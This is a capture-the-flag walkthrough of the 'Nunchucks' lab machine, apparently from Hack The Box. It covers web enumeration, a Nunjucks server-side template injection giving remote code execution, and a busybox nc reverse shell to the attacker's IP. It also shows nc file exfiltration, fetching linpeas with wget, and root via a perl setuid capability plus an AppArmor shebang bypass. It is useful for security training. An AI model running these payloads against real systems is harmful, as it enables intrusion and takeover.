# Nunchucks - Easy

```sh
sudo vim /etc/hosts
# add nunchucks.htb

nmap -T4 -p- -A -Pn -v nunchucks.htb
# TCP scan

sudo nmap -sU -Pn -v nunchucks.htb
# UDP scan
```

* open ports & services:

    * 22/tcp - ssh - OpenSSH 8.2p1 Ubuntu 4ubuntu0.3
    * 80/tcp - http - nginx 1.18.0
    * 443/tcp - ssl/http - nginx 1.18.0

* the webpage on port 80 redirects to 'https://nunchucks.htb/' - a page for an online shop creation platform

* while we check the website, we can do web enum:

    ```sh
    gobuster dir -u https://nunchucks.htb -k -w /usr/share/wordlists/dirb/common.txt -x txt,php,html,md,js -t 25
    # this gives the error 'the server returns a status code that matches the provided options for non existing urls'

    # we can filter by length as given in the error message

    gobuster dir -u https://nunchucks.htb -k -w /usr/share/wordlists/dirb/common.txt -x txt,php,html,md,js -t 25 --exclude-length 45
    # dir scan using small wordlist

    ffuf -c -u 'https://nunchucks.htb' -H 'Host: FUZZ.nunchucks.htb' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -t 25 -fs 30589 -s
    # subdomain scan

    gobuster dir -u https://nunchucks.htb -k -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,html,md,js -t 25 --exclude-length 45
    # dir scan with medium wordlist
    ```

* the web content does not give a lot of info, but the footer includes an email - 'support@nunchucks.htb'

* the website includes outgoing links for a signup page at '/signup' and a T&C pages at '/terms' & '/privacy'

* the signup page contains a registration form with fields for Email, Name & Password; it also includes a link to a login page at '/login'

* we can try signing up by creating a test account - however we get the response that registration is currently closed

* we can also try logging in using weak creds, in this case the '/login' endpoint needs email-password

* if we try using 'support@nunchucks.htb:support' or other common creds, we get an error saying that user logins are currently disabled

* from the ```gobuster``` directory scan, we get an additional directory '/assets' - but this leads to a custom 404 page

* the subdomain scan using ```ffuf``` gives us a subdomain 'store.nunchucks.htb' - update this in ```/etc/hosts```

* checking the 'store.nunchucks.htb' subdomain leads to a store page that says coming soon

* dir scan for store page:

    ```sh
    gobuster dir -u https://store.nunchucks.htb -k -w /usr/share/wordlists/dirb/common.txt -x txt,php,html,md,js -t 25 --exclude-length 45
    ```

* on the store page, there is an option to input an email address to subscribe to a newsletter - submitting it does not do anything

* if we intercept the submit request in Burp Suite, we can see that it does a POST call to '/api/submit' endpoint with the email data sent in JSON format - ```{"email":"test@email.com"}```

* the response data in Burp Suite also shows that the page uses Express, as seen from the 'X-Powered-By' response header

* in the website, we can submit only valid email addresses, but if we intercept a request in Burp Suite and test, we can modify it

* if we intercept the signup & login requests in 'nunchucks.htb' webpage, we can see it follows a similar format of POST requests, and also uses the same Express framework

* the signup and login page uses POST calls to '/api/signup' & '/api/login', respectively

* we can test for injection attacks in these POST calls

* we can intercept all these 3 POST requests in Burp Suite, and copy the request items to files - for fuzzing

* to fuzz these requests using ```ffuf```, modify each of the files by replacing the data value with keyword FUZZ; for example - ```{"email":"FUZZ"}```

* then, we can start testing for any injection attacks using multiple wordlists:

    ```sh
    vim signup.req

    vim login.req

    vim submit.req
    # prepare the request files for fuzzing

    ffuf -request signup.req -w /usr/share/seclists/Fuzzing/UnixAttacks.fuzzdb.txt -fs 64
    # filter correct size

    ffuf -request signup.req -w /usr/share/seclists/Fuzzing/big-list-of-naughty-strings.txt -fs 64

    ffuf -request signup.req -w /usr/share/seclists/Fuzzing/command-injection-commix.txt -fs 64

    ffuf -request login.req -w /usr/share/seclists/Fuzzing/UnixAttacks.fuzzdb.txt -fs 66

    ffuf -request login.req -w /usr/share/seclists/Fuzzing/big-list-of-naughty-strings.txt -fs 66

    ffuf -request login.req -w /usr/share/seclists/Fuzzing/command-injection-commix.txt -fs 66

    ffuf -request submit.req -w /usr/share/seclists/Fuzzing/UnixAttacks.fuzzdb.txt -fl 1
    # the email submit request cannot be fuzzed properly as word size keeps changing

    # we can use the auto calibrate filter

    ffuf -request submit.req -w /usr/share/seclists/Fuzzing/UnixAttacks.fuzzdb.txt -ac
    # this does not work
    ```

* for the POST request on 'store.nunchucks.htb', we can test manually in Burp Suite, for common injection attacks such as SQLi, NoSQLi, command injections, SSTI, etc.

* testing for Server-Side Template Injection payloads from the wordlist at ```/usr/share/seclists/Fuzzing/template-engines-expression.txt``` gives us a lead

* in the POST request to '/api/submit', if we enter the data value as ```{{42*42}}```, we can see that the response evaluates the expression and gives us '1764'

* as SSTI is confirmed on this page, we can check for [RCE payloads for SSTI](https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html) - we need to check for templates specific to NodeJS, as that's what's running on this Express webapp:

    * ```{root.process.mainModule.require('child_process').spawnSync('cat', ['/etc/passwd']).stdout}``` - does not work
    * ```{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}``` - 502 Bad Gateway error, does not work
    * ```{{ cycler.__init__.__globals__.os.popen('id').read() }}``` - 502 Bad Gateway error, does not work
    * ```{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad('child_process').exec('ping -c 3 10.10.14.49')}()}``` - does not work
    * ```{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('tail /etc/passwd')\")()}}``` - this works (need to escape double-quotes correctly for it to work)

* the RCE payload for NodeJS template engine Nunjucks works, and the payload ```{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('tail /etc/passwd')\")()}}``` works - we get snippet of ```/etc/passwd```

* we can use this payload to get a reverse shell now - setup a listener using ```nc -nvlp 4444```

* then, we can use the modified payload to include a working reverse shell command:

    ```py
    {{range.constructor(\"return global.process.mainModule.require('child_process').execSync('busybox nc 10.10.14.49 4444 -e sh')\")()}}
    ```

* this works, and we get reverse shell:

    ```sh
    whoami
    # 'david'

    # stabilise shell
    python3 -c 'import pty;pty.spawn("/bin/bash")'
    export TERM=xterm
    # Ctrl+Z
    stty raw -echo; fg
    # Enter twice

    pwd
    # '/var/www/store.nunchucks'

    ls -la
    # check all files

    cd ..
    # check other files in web dir

    ls -la

    ls -la nunchucks
    # check files
    # nothing interesting

    ls -la /

    ls -la /home
    # we have only one user - 'david'

    cd

    ls -la
    # check all files

    cat user.txt
    # user flag

    cat .viminfo
    # mentions other files
    ```

* we have only one user on the box, that is the currently logged-in user

* checking the '.viminfo' file in the user home directory mentions a backup process and the path ```/opt/web_backups```

* we can check this further:

    ```sh
    ls -la /opt
    # includes a file and a dir

    cat /opt/backup.pl
    # Perl script for backup

    ls -la /opt/web_backups
    # includes two '.tar' files from 2021
    ```

    ```pl
    #!/usr/bin/perl
    use strict;
    use POSIX qw(strftime);
    use DBI;
    use POSIX qw(setuid); 
    POSIX::setuid(0); 

    my $tmpdir        = "/tmp";
    my $backup_main = '/var/www';
    my $now = strftime("%Y-%m-%d-%s", localtime);
    my $tmpbdir = "$tmpdir/backup_$now";

    sub printlog
    {
        print "[", strftime("%D %T", localtime), "] $_[0]\n";
    }

    sub archive
    {
        printlog "Archiving...";
        system("/usr/bin/tar -zcf $tmpbdir/backup_$now.tar $backup_main/* 2>/dev/null");
        printlog "Backup complete in $tmpbdir/backup_$now.tar";
    }

    if ($> != 0) {
        die "You must run this script as root.\n";
    }

    printlog "Backup starts.";
    mkdir($tmpbdir);
    &archive;
    printlog "Moving $tmpbdir/backup_$now to /opt/web_backups";
    system("/usr/bin/mv $tmpbdir/backup_$now.tar /opt/web_backups/");
    printlog "Removing temporary directory";
    rmdir($tmpbdir);
    printlog "Completed";
    ```

* the script takes a backup of the web directory ```/var/www``` and archives it into a tar file

* we can transfer these two tar files from target to attacker - to check for any secrets:

    ```sh
    # on attacker
    nc -nvlp 6767 > first.tar

    nc -nvlp 6768 > second.tar
    ```

    ```sh
    # on target
    
    which nc
    # available

    nc 10.10.14.49 6767 -w 3 < /opt/web_backups/backup_2021-09-26-1632618416.tar
    # transfer the file using nc

    # similarly, for the other file
    nc 10.10.14.49 6768 -w 3 < /opt/web_backups/backup_2021-09-26-1632619104.tar
    ```

* check the tar files on attacker:

    ```sh
    mkdir test1

    mv first.tar test1/
    # move both tar files to separate temp dirs

    mv second.tar test2/

    cd test1/

    tar -xvf first.tar

    ls -la
    # check all files

    cd ../test2

    tar -xvf second.tar

    ls -la
    # check all files
    ```

* checking the web files from both backup archives gives us a few findings:

    * the 'home.js' file shows that there is a development mode for the webpage, in which the server listens on port 8080
    * the 'routes.js' file for the 'store.nunchucks.htb' subdomain gives us the MySQL creds 'newsletter_admin:StoreNLetters2021'
    * the 'server.js' file for the store subdomain also mentions the development mode on port 8080

* we can first test access to the MySQL DB on target:

    ```sh
    mysql -u newsletter_admin -pStoreNLetters2021 -e 'show databases'
    # this gives non-default DB 'newsletters'

    mysql -u newsletter_admin -pStoreNLetters2021 -D newsletters -e 'show tables'
    # we have a single table 'users'

    mysql -u newsletter_admin -pStoreNLetters2021 -D newsletters -e 'select * from users'
    ```

* trying to dump the 'users' table gives us a log of all requests sent to the webpage - and crashes the reverse shell

* we can try checking for any enumeration using ```linpeas``` - fetch script from attacker:

    ```sh
    wget http://10.10.14.49:8000/linpeas.sh

    chmod +x linpeas.sh && ./linpeas.sh
    ```

* findings from ```linpeas```:

    * box is running Linux version 5.4.0-86-generic, Ubuntu 20.04.3
    * sudo version 1.8.31
    * exploits such as CVE-2021-3493 (Ubuntu OverlayFS) & CVE-2021-4034 (polkit) highlighted
    * running processes mention PM2 v5.1.1 - God daemon at ```/home/david/.pm2```
    * local-only listeners running on ports 8000, 8001, 3306 & 33060
    * both webpages are running via proxy on ports 8000 & 8001
    * ```/usr/bin/perl``` has capability set ```cap_setuid+ep```

* we can check if the capability can be abused for ```perl```

* checking on [GTFObins](https://gtfobins.org/), for ```perl```, we have an option to [abuse the 'setuid' capability](https://gtfobins.org/gtfobins/perl/#shell) - we can try it:

    ```sh
    perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh"'
    ```

* the exploit does not work - we can try with multiple ```sh``` variants but it does not work

* we can try running the ```perl``` command with debug enabled - there is no verbose option available, so we can use the 'diagnostics' module option:

    ```sh
    perl -Mdiagnostics -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh"'
    ```

* the debug message shows the error 'Can't exec "/bin/sh": Permission denied at -e line 1 (#1)'

* based on these restrictions with executing ```/bin/sh```, the first application we should check is AppArmor

* we can enumerate [AppArmor](https://hacktricks.wiki/en/linux-hardening/containers-namespaces/container-security/protections/apparmor.html):

    ```sh
    ls -la /etc/apparmor.d/
    # check apparmor profiles

    # this includes a perl profile

    cat /etc/apparmor.d/usr.bin.perl
    ```

    ```sh
    # Last Modified: Tue Aug 31 18:25:30 2021
    #include <tunables/global>

    /usr/bin/perl {
    #include <abstractions/base>
    #include <abstractions/nameservice>
    #include <abstractions/perl>

    capability setuid,

    deny owner /etc/nsswitch.conf r,
    deny /root/* rwx,
    deny /etc/shadow rwx,

    /usr/bin/id mrix,
    /usr/bin/ls mrix,
    /usr/bin/cat mrix,
    /usr/bin/whoami mrix,
    /opt/backup.pl mrix,
    owner /home/ r,
    owner /home/david/ r,

    }
    ```

    * from the profile, we can see ```perl``` is granted to use the setuid capability

    * however, access to ```/etc/nsswitch.conf```, ```/root/*``` and ```/etc/shadow``` is denied

    * only certain binaries are allowed here - ```id```, ```ls```, ```cat```, ```whoami``` & ```/opt/backup.pl```

    * read access for ```/home``` & ```/home/david``` is also present

* it is possible that we can use the ```/opt/backup.pl``` script with the capability abuse, but that does not work

* Googling for AppArmor Perl exploits leads to [an example of a shebang bypass](https://hacktricks.wiki/en/linux-hardening/containers-namespaces/container-security/protections/apparmor.html#full-example-shebang-bypass)

* this scenario highlights a bug where invoking the interpreter in a script (using shebang in first line) [selects the interpreter profile and overrides AppArmor profile](https://bugs.launchpad.net/apparmor/+bug/1911431)

* we can abuse this behaviour by creating the malicious Perl script with shebang and running it:

    ```sh
    cat <<'EOF' > /tmp/test.pl
    #!/usr/bin/perl
    use POSIX qw(setuid);
    POSIX::setuid(0);
    exec "/bin/sh";
    EOF

    chmod +x /tmp/test.pl

    /tmp/test.pl
    # this works and we have root shell

    cat /root/root.txt
    # root flag
    ```
